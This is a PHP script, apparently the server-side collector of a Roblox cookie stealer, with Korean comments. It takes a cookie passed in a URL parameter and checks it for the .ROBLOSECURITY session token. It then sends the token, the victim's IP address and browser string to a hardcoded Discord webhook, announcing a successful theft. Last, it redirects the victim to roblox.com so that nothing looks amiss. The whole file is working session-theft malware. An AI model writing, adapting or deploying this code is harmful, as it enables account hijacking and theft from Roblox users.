<?php
$cookie = $_GET['c'] ?? '';
$ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$ua = $_GET['ua'] ?? $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
$time = date('Y-m-d H:i:s');

if (strpos($cookie, '.ROBLOSECURITY') !== false) {
    $webhook = "https://discord.com/api/webhooks/1435247395175661598/yggrIJ6AkZhGzqbZmR62AkX0MTSFBUqtFrOjT3JWlyESlkagr4AZn6HXmIu_yYxGf8kR";
    $data = [
        "content" => "**iOS 로블록스 쿠키 탈취 성공!**",
        "embeds" => [[
            "title" => "Roblox Cookie (iOS)",
            "color" => 3066993,
            "fields" => [
                ["name" => "Cookie", "value" => "```$cookie```"],
                ["name" => "IP", "value" => $ip],
                ["name" => "브라우저", "value" => $ua],
                ["name" => "시간", "value" => $time]
            ],
            "footer" => ["text" => "iOS Auto Stealer v1.0"]
        ]]
    ];

    $ch = curl_init($webhook);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);

    // 대상에게 정상처럼 보이게 리다이렉트
    header("Location: https://www.roblox.com");
    exit;
}
?>